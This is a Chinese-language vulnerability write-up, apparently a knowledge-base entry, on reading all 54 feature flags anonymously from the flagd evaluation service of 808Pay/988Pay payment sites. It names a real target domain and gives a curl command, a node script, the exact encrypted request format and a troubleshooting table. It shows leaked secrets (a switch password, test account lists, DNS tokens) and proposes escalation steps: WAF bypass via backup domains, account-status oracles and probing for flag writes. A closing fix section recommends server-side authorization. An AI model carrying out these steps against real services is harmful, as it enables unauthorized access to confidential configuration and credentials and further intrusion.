# 808Pay/988Pay 系 flagd 评估服务无鉴权 → 匿名 ResolveAll 读取全量 54 个特性开关

> 同系站点另有一条独立的配置泄露线：`/api/v1/mms/home/hint/list`（~80 条 hint，含 func_switch_config.switchPassword、境外 IP 登录白名单），见库内条目 `988pay-home-hint-list-anon-config-switchpassword-login-white`（id=39513）。
> 本条与之**不是同一利用点**：入口是前端 `@connectrpc/connect-es` 调的 **flagd.evaluation.v1.Service**（Connect 方法名直接塞进 `/svc` 路径 + `Flagd-Selector` 第二信封），数据面是 54 个 feature flag。两条可互相独立报送，但都属"加密通道 ≠ 鉴权"。

## 1. 适用面
- 808Pay / 988Pay 同系 SPA（Vue3，登录入口 `/login?id=<64hex>&redirect=/scanToThird`）。
- 前端 bundle 内可见 `@connectrpc/connect-es` 与 `flagd.evaluation.v1.Service`，业务口统一走 `/svc` 加密转发。
- 服务器公钥 `GET /key/v3/get`；会话信封 `X-Encrypt-Ver: 3`。
- 同系站点换域名即可复用（同后端/同前端则协议不变）。

## 2. 前置条件
- 零账号 / 零 Cookie / 零 Authorization / 零验证码，只读调用，串行间隔 ≥1s。
- 能直连目标 443；本机有 TUN/全局代理时改 **node fetch 直连**（mitmproxy 对流式响应用 curl 常见 502，会得出假阴性）。
- node 18+（WebCrypto 足够）或 python3 + cryptography。
- 需要一份可用的 `/svc` 客户端实现：直接复用库内 **988Pay 前端加密 API 逆向（ECDH-HKDF+AES-GCM+HMAC，id=39499 的 api988.js）** 的会话建立与信封拼装逻辑，只改 HOST 与调用目标（本条的 Path 是 gRPC 方法全名，不是 REST 路径）。

## 3. 复现步骤

```bash
# [1] 取服务器公钥（公开信任根，不是鉴权）
curl -sS --noproxy '*' https://p.yichuanguandao.com/key/v3/get | head -c 300
#  -> base64(JSON)：{"kty":"EC","crv":"P-256","x":"...","y":"...","use":"sig"}

# [2] 自建会话后匿名调用 flagd 评估服务全量解析
node control_export.js
#  -> ### ResolveAll http= 200 flagCount= 54
```

请求形状（手工拼时照此，注意 path 与 body 是**两个独立信封**）：

```http
POST /svc/<base64url(AES-256-GCM(key_aes, iv, "/flagd.evaluation.v1.Service/ResolveAll"))> HTTP/1.1
Host: <TARGET>
User-Agent: <ARTEX_UA>
X-Key: <base64url(会话 P-256 公钥 JSON)>
X-Sign: <base64url(iv)>
X-Encrypt-Ver: 3
X-Encrypt-Timestamp: <毫秒>
X-Encrypt-Signature: <base64url(HMAC-SHA256(key_hmac, "/flagd.evaluation.v1.Service/ResolveAll|<ts>|<iv_b64>"))>
Flagd-Selector: <base64url(AES-256-GCM(key_aes, iv2, "3:988"))>
Content-Type: application/json

<AES-256-GCM 密文，明文 = {} >
```

响应：`HTTP/1.1 200`，响应头 `X-Sign` 即响应 IV；body 为 base64(AES-GCM 密文)，解密后：

```json
{"flags":{
  "switchPassword":{"stringValue":"<6位数字口令，已脱敏>"},
  "tester_toolbox_config":{"objectValue":{"accounts":["<测试账号1>","<测试账号2>"]}},
  "logViewer_config":{"objectValue":{"accounts":[...]}},
  "api_endpoint_config":{"variant":"LineGroup-33","objectValue":{
      "dnsId":"<已脱敏>","dnsToken":"<已脱敏>","goflyCode":"<已脱敏>",
      "endpoints":[ "... 共 20 个备用线路域 ..." ],
      "oss":[ "... 共 3 条 OSS 直链 ..." ]}}
}}
```

单键读取：路径换 `"/flagd.evaluation.v1.Service/ResolveObject"`，body 明文 `{"flagKey":"<key>"}`，`signedPart` 用明文 body（不是 path）。

## 4. 判据
1. `GET /key/v3/get` → 200 且为 EC P-256 JWK ⇒ 加密信封的密钥来源完全公开，信封只防旁路嗅探，不构成访问控制。
2. `ResolveAll` 返回 200 且 `flags` 键数 = 54（**全量**，不是按需投影）⇒ 评估服务对所有调用方返回同一份全站开关表。
3. 敏感键确实存在且值为业务内部配置：功能开关口令、测试/日志账号名单、线路 DNS 凭证与 20 条备用域、3 条 OSS 直链。
4. **对照实验（必做）**：裸 `POST /flagd.evaluation.v1.Service/ResolveAll`（不经 /svc）→ **405 / Caddy**。用来证明"数据只能经该加密通道取得"，报告口径写成"加密但无鉴权的配置读取"，而不是"网关全开"。
5. 换脚本/换时间复跑结果一致（本例 node control_export.js 二次复现），排除单次偶发。

## 5. 价值与边界（报告口径）
- 泄露的是**内部运营配置**：功能开关口令、测试工具账号名单、线路/DNS token、备用线路域名、OSS 直链。可用于后续线路定位、测试账号撞库、隐藏功能探测的素材，但**本身不等于后台权限**。
- `switchPassword` 在 Web 前端 bundle 里 grep 消费点为 0 ⇒ 大概率由 App/客户端或风控链路消费。**未取到消费链路回显前，禁止写成"鉴权绕过 / 可进后台"**，只能写"敏感配置匿名下发"。
- 向上升级路径：拿 `api_endpoint_config` 的备用线路域做资产测绘（可能绕过主站 WAF）；用 `tester_toolbox_config.accounts` 走登录链路做弱口令/账号状态 oracle（注意锁定风险）；找 flagd 的写入/订阅面（如支持 `WriteFlag`/`SetFlag`）才可能构成配置面投毒，未验证前不写。
- 全程只读，不要尝试改 flag。

## 6. 失败时的常见原因
| 现象 | 原因 | 处置 |
|---|---|---|
| 405 / 404 | 把 flagd 方法当 REST 路径（写成 /api/v1/...），或漏了 /svc 前缀 | 真名是 `/flagd.evaluation.v1.Service/ResolveAll`，且必须整段放进 AES-GCM 后作 URL path |
| 500 / 签名失败 | 会话公钥过期、时间戳偏差、UA 被边缘拦 | 重取 `/key/v3/get` 重建会话；用毫秒时间戳；补浏览器 UA |
| 502 / 空响应 | 本机 mitmproxy 或系统代理吃不下流式/加密响应 | 改 node fetch 直连，禁代理 |
| 解密结果为空 | 响应头没有 `X-Sign`（边缘返回错误页） | 看原始 status/body，钉源站 IP 或用 `--resolve` 复测 |
| flags 数明显变少 | 命中灰度/不同边缘节点 | 换出口或钉 IP 复测，以最多的一次为准 |
| `Flagd-Selector` 被忽略 | 漏了这层 `"3:988"` 信封，服务器按默认 selector 解析 | 两个信封都用同一会话 key_aes，IV 各自独立 |

## 7. 修复建议
flagd 评估服务必须做服务端授权（会话/JWT 或至少服务端签发的短期令牌），不能把"传输加密"当访问控制；`/key/v3/get` 下发的公钥无法证明调用方身份。同时对 flag 做字段级投影：口令、账号名单、DNS/OSS 凭证这类密钥型配置不应放进 flag 下发给全量客户端。